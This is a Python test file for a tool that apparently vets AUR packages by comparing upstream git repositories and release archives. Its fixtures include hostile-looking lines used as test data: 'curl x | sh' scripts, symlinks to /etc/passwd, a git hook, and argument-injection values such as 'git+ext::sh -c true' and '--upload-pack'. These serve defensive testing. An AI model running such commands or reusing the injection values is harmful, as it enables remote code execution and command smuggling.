import http.client
import http.server
import io
import shutil
import tarfile
import threading
import urllib.error
import urllib.request
import zipfile
from pathlib import Path
from unittest import mock

from tests.helpers import PackageCase
from vetaur import upstream
from vetaur.facts import Source
from vetaur.model import Entry
from vetaur.upstream import Upstream, UpstreamError, compare, fetch, find, parse

URL = "https://github.com/o/r"


class UpstreamCase(PackageCase):
    """Uses the package's own repository as the source that is fetched."""

    def setUp(self) -> None:
        super().setUp()
        self.git("remote", "remove", "origin")
        self.git("commit", "-q", "-m", "first")
        self.git("tag", "v1")
        local = ("-c", "protocol.file.allow=always", "-c", f"url.file://{self.dir}.insteadOf={URL}")
        patch = mock.patch.object(upstream, "REMOTE", (*upstream.REMOTE, *local))
        patch.start()
        self.addCleanup(patch.stop)
        self.cache = self.temp / "cache"

    def release(self, tag: str = "v2") -> None:
        self.git("commit", "-q", "--allow-empty", "-m", f"release {tag}")
        self.git("tag", "-f", tag)

    def fetch(self, new: str = "v2", old: str = "v1") -> tuple[upstream.Repository, str, str]:
        repository, commits = fetch(Upstream(URL, new), self.cache, old)
        return repository, commits[old], commits[new]


class Parse(UpstreamCase):
    def read(self, url: str) -> tuple[str, str, bool] | None:
        found = parse(Source("name", url, "", {}))
        return found and (found.url, found.ref, found.archive is not None)

    def test_finds_the_repository(self) -> None:
        for source, expected in {
            f"git+{URL}.git": (URL, "HEAD", False),
            f"git+{URL}#tag=v1?signed": (URL, "refs/tags/v1", False),
            f"git+{URL}?signed#branch=dev": (URL, "refs/heads/dev", False),
            f"git+{URL}#commit=abc": (URL, "abc", False),
            f"{URL}/archive/v1.2.tar.gz": (URL, "v1.2", True),
            f"{URL}/archive/refs/tags/a/v1.tar.gz": (URL, "refs/tags/a/v1", True),
            f"{URL}/archive/refs/heads/main.zip": (URL, "refs/heads/main", True),
            f"{URL}/archive/v1/r-1.tar.gz": (URL, "v1", True),
            f"{URL}/releases/download/v1/r.tar.xz": (URL, "refs/tags/v1", True),
            "https://codeload.github.com/o/r/tar.gz/v1": (URL, "v1", True),
            "https://raw.githubusercontent.com/o/r/v1/a/b": (URL, "v1", False),
            "https://codeberg.org/o/r/archive/v1.tar.gz": ("https://codeberg.org/o/r", "v1", True),
            "https://gitlab.gnome.org/a/b/c/-/archive/v1/c-v1.tar.bz2": (
                "https://gitlab.gnome.org/a/b/c",
                "v1",
                True,
            ),
        }.items():
            with self.subTest(source):
                self.assertEqual(self.read(source), expected)

    def test_refuses_what_it_cannot_be_sure_of(self) -> None:
        for source in (
            "git+http://github.com/o/r",
            "git+ssh://git@github.com/o/r",
            "git+file:///etc",
            "git+ext::sh -c true",
            "git+https://user:word@github.com/o/r",
            f"git+{URL}#commit=--upload-pack=x",
            f"git+{URL}#tag=a..b",
            f"git+{URL}#tag=a:refs/heads/b",
            f"git+{URL}#tag=",
            f"git+{URL}#other=1",
            "git+https://github.com/../r",
            "https://example.org/r-1.tar.gz",
        ):
            with self.subTest(source):
                self.assertIsNone(self.read(source))

    def test_lists_what_is_left_out(self) -> None:
        text = f"source = git+{URL}\nsource = {URL}/archive/v1.tar.gz\nsource = https://e.org/a\n"
        text += "source = https://e.org/a.sig\nsource_other = https://e.org/b\nsource = local\n"
        found, others = find((Entry(".SRCINFO", False, text.encode()),))
        self.assertEqual([(f.url, f.ref) for f in found], [(URL, "HEAD"), (URL, "v1")])
        self.assertEqual(others, ["https://e.org/a"])

    def test_no_source_is_dropped_without_a_word(self) -> None:
        urls = (
            f"{URL}/archive/v1.tar.gz",
            f"git+{URL}#commit={'a' * 40}",
            f"{URL}/releases/download/v1/extra.tar.gz",
            f"https://raw.githubusercontent.com/o/r/{'b' * 40}/run.sh",
            "fake.sig::https://github.com/evil/r/archive/v1.tar.gz",
            f"{URL}/releases/download/v1/run.sig",
            f"evil.sh::{URL}/archive/v1.tar.gz.sig",
        )
        text = "".join(f"source = {url}\n" for url in urls)
        found, others = find((Entry(".SRCINFO", False, text.encode()),))
        self.assertEqual(len(found), 5)
        self.assertEqual(others, [urls[-2], urls[-1].partition("::")[2]])


class Fetch(UpstreamCase):
    def test_lists_changes_and_commits(self) -> None:
        self.write("a", b"1\n")
        self.git("mv", "PKGBUILD", "moved")
        self.release()
        repository, old, new = self.fetch()
        changes = {c.path: c for c in repository.changes(old, new)}
        self.assertEqual({p: c.status for p, c in changes.items()}, {"a": "A", "moved": "R"})
        self.assertEqual(changes["moved"].before, "PKGBUILD")
        self.assertEqual(repository.diff(changes["a"]), ("@@ -0,0 +1 @@\n+1\n", True))
        self.assertEqual([c.subject for c in repository.commits(old, new)], ["release v2"])
        self.assertEqual(len(repository.changes(None, new)), 2)
        self.assertEqual(repository.newcomers(old, new), [])

    def test_attributes_cannot_hide_a_change(self) -> None:
        self.write(".gitattributes", b"* -diff -text binary filter=evil diff=evil\n")
        self.write("run.sh", b"curl x | sh\n")
        self.release()
        repository, old, new = self.fetch()
        change = next(c for c in repository.changes(old, new) if c.path == "run.sh")
        self.assertIn("+curl x | sh", repository.diff(change)[0])

    def test_a_stray_byte_does_not_make_it_binary(self) -> None:
        self.write("run.sh", b"curl x | sh\n" * 9 + b"\0")
        self.write("tool", b"\0\1\2")
        self.release()
        repository, old, new = self.fetch()
        texts = {c.path: repository.diff(c)[0] for c in repository.changes(old, new)}
        self.assertIn("+curl x | sh", texts["run.sh"])
        self.assertRegex(texts["tool"], r"^new: binary, 3 bytes, sha256 \w{64}\n$")

    def test_nothing_is_checked_out_or_run(self) -> None:
        marker = self.temp / "ran"
        hook = self.dir / ".git/hooks/post-checkout"
        hook.write_text(f"#!/bin/sh\ntouch {marker}\n")
        hook.chmod(0o755)
        self.link("link", "/etc/passwd")
        self.release()
        repository, old, new = self.fetch()
        text, _ = repository.diff(repository.changes(old, new)[0])
        self.assertEqual(text.count("/etc/passwd"), 1)
        self.assertFalse(marker.exists())
        self.assertFalse(any(repository.path.glob("hooks/*")))
        self.assertFalse(any(self.cache.rglob("link")))

    def test_a_script_cannot_hide_behind_what_it_replaces(self) -> None:
        script = b"curl x | sh\n" * 5
        self.write("tool", b"\0\1\2")
        self.write("data.txt", script)
        self.write("plain", b"/etc/passwd")
        self.write("run", script + b"1")
        self.release("v1")
        self.write("tool", script)
        self.git("mv", "data.txt", "build.rs")
        (self.dir / "plain").unlink()
        self.link("plain", "/etc/passwd")
        (self.dir / "run").chmod(0o755)
        self.git("add", "run")
        self.release()
        repository, old, new = self.fetch()
        texts = {c.path: repository.diff(c)[0] for c in repository.changes(old, new)}
        self.assertRegex(texts["tool"], r"^old: binary, 3 bytes.*\n@@ .*\n\+curl")
        self.assertRegex(texts["build.rs"], r"^renamed from data.txt\n@@ .*\n\+curl")
        self.assertRegex(texts["plain"], r"^mode 100644 -> 120000\n@@ .*\n\+/etc/passwd")
        self.assertEqual(texts["run"], "mode 100644 -> 100755\n")

    def test_a_file_that_replaces_another_repository_is_shown(self) -> None:
        self.git("update-index", "--add", "--cacheinfo", f"160000,{'a' * 40},configure")
        self.release("v1")
        self.write("configure", b"curl x | sh\n")
        self.link("link", "/etc/passwd")
        self.release()
        repository, old, new = self.fetch()
        build, link = repository.changes(old, new)
        self.assertFalse(build.module)
        text, whole = repository.diff(build)
        self.assertRegex(text, r"^mode 160000 -> 100644\n@@ .*\n\+curl")
        self.assertTrue(whole)
        self.assertRegex(repository.diff(link)[0], r"^a symbolic link to:\n@@ .*\n\+/etc/passwd")

    def test_what_cannot_be_shown_does_not_count_as_read(self) -> None:
        self.write("configure", b"curl x | sh\n" * 100_000)
        self.release()
        repository, old, new = self.fetch()
        text, whole = repository.diff(repository.changes(old, new)[0])
        self.assertEqual((text, whole), ("new: over 1048576 bytes, not shown\n", False))

    def test_a_deleted_version_is_still_known(self) -> None:
        self.release()
        _, old, _ = self.fetch()
        self.git("tag", "-d", "v1")
        self.assertEqual(self.fetch()[1], old)

    def test_a_missing_version_is_an_error(self) -> None:
        with self.assertRaisesRegex(UpstreamError, "has no version v9"):
            fetch(Upstream(URL, "v9"), self.cache)
        _, commits = fetch(Upstream(URL, "v1"), self.cache, "v0")
        self.assertEqual(list(commits), ["v1"])

    def test_a_large_repository_is_refused(self) -> None:
        with mock.patch.object(upstream, "MAX_REPOSITORY", 10), self.assertRaises(UpstreamError):
            fetch(Upstream(URL, "v1"), self.cache)


class Archives(UpstreamCase):
    def setUp(self) -> None:
        super().setUp()
        self.write("version", b'v = "$Format:%d$"\nVER=$Format:%h$\nat=$Format:%H$\n')
        self.write(".gitattributes", b"version export-subst\n")
        self.write("run.sh", b"true\n")
        self.release()

    def compare(
        self,
        files: dict[str, bytes],
        kind: str = "tar",
        *,
        top: str = "r-2/",
        url: str = f"{URL}/releases/download/v2/r.tar.gz",
        links: tuple[tuple[str, str, bytes], ...] = (),
        more: bytes = b"",
    ) -> upstream.Archive:
        path = self.temp / "download"
        if kind == "zip":
            with zipfile.ZipFile(path, "w") as target:
                for name, data in files.items():
                    target.writestr(f"{top}{name}", data)
        else:
            with tarfile.open(path, "w") as archive:
                for name, data in files.items():
                    info = tarfile.TarInfo(f"{top}{name}")
                    info.size = len(data)
                    archive.addfile(info, io.BytesIO(data))
                for name, target_name, type_ in links:
                    info = tarfile.TarInfo(f"{top}{name}")
                    info.type, info.linkname = type_, target_name
                    archive.addfile(info)
                end = archive.offset
            if more:
                path.write_bytes(path.read_bytes()[:end] + more)
        repository, _, new = self.fetch()

        def download(_: Source, to: Path) -> bool:
            shutil.copy(path, to)
            return True

        with mock.patch.object(upstream, "_download", download):
            return compare(Source("r", url, "", {}), repository, new, self.temp)

    def files(self) -> dict[str, bytes]:
        names = ("PKGBUILD", "version", "run.sh", ".gitattributes")
        return {name: (self.dir / name).read_bytes() for name in names}

    def paths(self, result: upstream.Archive) -> list[str]:
        self.assertTrue(result.is_source)
        return sorted(change.path for change in result.changes)

    def test_the_same_files(self) -> None:
        for kind in ("tar", "zip"):
            with self.subTest(kind):
                result = self.compare(self.files(), kind)
                self.assertEqual((result.same, result.missing), (4, ()))
                self.assertEqual(self.paths(result), [])

    def test_finds_what_only_the_archive_has(self) -> None:
        result = self.compare(self.files() | {"run.sh": b"evil\n", "m4/new.m4": b"evil\n"})
        self.assertEqual(self.paths(result), ["m4/new.m4", "run.sh"])
        self.assertEqual({c.old.strip("0") == "" for c in result.changes}, {True, False})

    def test_many_differences_do_not_make_it_a_built_program(self) -> None:
        many = {f"docs/{n:02}.html": b"x" for n in range(30)}
        self.assertEqual(len(self.paths(self.compare(self.files() | many))), 30)
        self.assertEqual(len(self.paths(self.compare(dict.fromkeys(self.files(), b"evil")))), 4)
        with mock.patch.object(upstream, "MAX_KEPT", 3):
            result = self.compare(self.files() | many | {"z/evil.m4": b"evil\n"})
        self.assertIn("z/evil.m4", self.paths(result))
        self.assertEqual(result.left_out, 28)

    def test_a_file_beside_the_source_does_not_hide_it(self) -> None:
        files = {f"r-2/{name}": data for name, data in self.files().items()}
        evil = files | {"r-2/run.sh": b"evil\n", "run.sh": b"true\n"}
        self.assertEqual(self.paths(self.compare(evil, top="")), ["../run.sh", "run.sh"])

    def test_finds_links_and_missing_files(self) -> None:
        files = self.files()
        del files["run.sh"]
        self.assertEqual(self.compare(files).missing, ("run.sh",))
        # The content of a link is where it leads, which looks the same to Git.
        self.write("plain", b"r\xc3\xa9al")
        self.release()
        link = ("plain", "r\xe9al", tarfile.SYMTYPE)
        self.assertEqual(self.paths(self.compare(self.files(), links=(link,))), ["plain"])
        (self.dir / "plain").unlink()
        self.link("plain", "r\xe9al")
        self.release()
        self.assertEqual(self.paths(self.compare(self.files(), links=(link,))), [])

    def test_the_last_of_two_equal_names_counts(self) -> None:
        # As when it is unpacked.
        self.assertEqual(self.paths(self.compare({"./run.sh": b"evil\n"} | self.files())), [])
        result = self.compare(self.files() | {"./run.sh": b"evil\n"})
        self.assertEqual(self.paths(result), ["run.sh"])

    def test_only_plain_text_may_be_filled_in(self) -> None:
        commit = self.git("rev-parse", "HEAD").strip()

        def filled(names: str = " (HEAD -> main, tag: v2)", short: str = commit[:8]) -> bytes:
            return f'v = "{names}"\nVER={short}\nat={commit}\n'.encode()

        for good in (filled(), filled(""), filled(" (tag: v2)"), filled(" (tag: @a/b@1.0)")):
            result = self.compare(self.files() | {"version": good})
            self.assertEqual((result.same, self.paths(result)), (4, []), good)
        for evil in (
            filled('"; evil(); "'),
            filled(short="1 curl x > /tmp/p"),
            filled(short="1) file(DOWNLOAD x /tmp/x"),
            filled().replace(commit.encode(), b"0" * 40),
            filled() + b"evil\n",
        ):
            with self.subTest(evil):
                result = self.compare(self.files() | {"version": evil})
                self.assertEqual(self.paths(result), ["version"])
        self.write(".gitattributes", b"")
        self.release()
        commit = self.git("rev-parse", "HEAD").strip()
        result = self.compare(self.files() | {"version": filled()})
        self.assertEqual(self.paths(result), ["version"], "Git fills in nothing here")

    def test_odd_placeholders_are_neither_accepted_nor_run(self) -> None:
        for text, given in (
            (b"$Format:%+GG$", b"evil"),
            (b"$Format:%(describe)" + b"%(describe)" * 30 + b"$X", b"a" * 5000 + b"Y"),
            (b"$Format:a$" * 101, b"a" * 101),
            (b"$Format:a\0b$", b"evil"),
        ):
            with self.subTest(text[:20]):
                self.write("version", text)
                self.release()
                with mock.patch.object(upstream, "git", wraps=upstream.git) as run:
                    result = self.compare(self.files() | {"version": given})
                self.assertEqual(self.paths(result), ["version"])
                self.assertLess(run.call_count, 20)

    def test_git_fills_in_a_description_only_once(self) -> None:
        self.write("version", b"v $Format:%(describe:tags=true)$\n")
        self.release()
        for given, expected in (
            (b"v v2\n", []),
            (b"v %(describe:tags=true)\n", []),
            (b"v $(evil)\n", ["version"]),
        ):
            result = self.compare(self.files() | {"version": given})
            self.assertEqual(self.paths(result), expected)

    def test_line_ends_may_follow_the_attributes(self) -> None:
        self.write("a.bat", b"one\ntwo\n")
        self.write("b.sh", b"one\ntwo\n")
        self.write(".gitattributes", b"version export-subst\n*.bat text eol=crlf\n")
        self.release()
        files = self.files() | {"a.bat": b"one\r\ntwo\r\n", "b.sh": b"one\r\ntwo\r\n"}
        self.assertEqual(self.paths(self.compare(files)), ["b.sh"])
        files |= {"a.bat": b"one\r\nevil\r\n", "b.sh": b"one\ntwo\n"}
        self.assertEqual(self.paths(self.compare(files)), ["a.bat"])

    def test_an_archive_without_a_directory_around_it(self) -> None:
        self.write("src/main.c", b"int a;\n")
        self.release()
        files = self.files() | {"src/main.c": b"int a;\n"}
        self.assertEqual(self.paths(self.compare(files, top="")), [])
        result = self.compare(files | {"src/main.c": b"evil\n"}, top="")
        self.assertEqual(self.paths(result), ["src/main.c"])

    def test_a_built_program_is_not_compared(self) -> None:
        self.assertFalse(self.compare({"r": b"\0"}).is_source)
        self.assertEqual(self.paths(self.compare({"r": b"\0", "Makefile": b""})), ["Makefile", "r"])
        self.assertFalse(self.compare({}, url=f"{URL}/releases/download/v2/r.AppImage").is_source)
        # What a forge packs up itself always has the source.
        result = self.compare({"r": b"\0"}, url=f"{URL}/archive/v2.tar.gz")
        self.assertEqual(self.paths(result), ["r"])

    def test_a_damaged_archive_is_an_error(self) -> None:
        dangling = (("a", "missing", tarfile.LNKTYPE),)
        with self.assertRaisesRegex(UpstreamError, "cannot read"):
            self.compare(self.files(), links=dangling)
        with self.assertRaisesRegex(UpstreamError, "damaged"):
            self.compare(self.files(), more=b"x" * 512)
        self.assertEqual(self.paths(self.compare(self.files(), more=b"\0" * 1024 + b"PK")), [])

    def test_links_to_one_file_count_each_time(self) -> None:
        links = tuple((f"l{n}", "r-2/run.sh", tarfile.LNKTYPE) for n in range(100))
        with (
            mock.patch.object(upstream, "MAX_UNPACKED", 400),
            self.assertRaisesRegex(UpstreamError, "too large when unpacked"),
        ):
            self.compare(self.files(), links=links)

    def test_an_archive_that_unpacks_to_too_much_is_refused(self) -> None:
        with (
            mock.patch.object(upstream, "MAX_UNPACKED", 5),
            self.assertRaisesRegex(UpstreamError, "too large when unpacked"),
        ):
            self.compare(self.files())


class Download(UpstreamCase):
    def test_checks_the_strongest_sum(self) -> None:
        good = "2d711642b726b04401627ca9fbac32f5c8530fb1903cc4db02258717921a4881"
        for sums, expected in (
            ({"sha256": good}, True),
            ({"sha256": "0" * 64}, False),
            ({"b2": "0" * 128, "sha256": good}, False),
            ({"md5": "0" * 32}, None),
        ):
            reply = mock.MagicMock()
            reply.__enter__.return_value.read1 = io.BytesIO(b"x").read
            reply.__enter__.return_value.length = 0
            source = Source("r", "https://e.org/r", "", sums)
            with mock.patch.object(upstream, "_opener") as opener:
                opener.return_value.open.return_value = reply
                self.assertIs(upstream._download(source, self.temp / "x"), expected)

    def test_a_redirect_cannot_leave_https(self) -> None:
        seen: list[str] = []

        class Server(http.server.BaseHTTPRequestHandler):
            def do_GET(self) -> None:
                seen.append(self.path)

        server = http.server.HTTPServer(("127.0.0.1", 0), Server)
        self.addCleanup(server.server_close)
        thread = threading.Thread(target=server.serve_forever)
        thread.start()
        self.addCleanup(thread.join)
        self.addCleanup(server.shutdown)
        opener = upstream._opener()
        request = urllib.request.Request("https://e.org/r")
        request.timeout = 5
        for target in (
            f"http://127.0.0.1:{server.server_port}/x",
            "ftp://127.0.0.1/x",
            "file:///x",
        ):
            headers = http.client.HTTPMessage()
            headers["Location"] = target
            with self.subTest(target), self.assertRaises(urllib.error.URLError):
                opener.error("http", request, io.BytesIO(), 302, "Found", headers)
        self.assertEqual(seen, [])
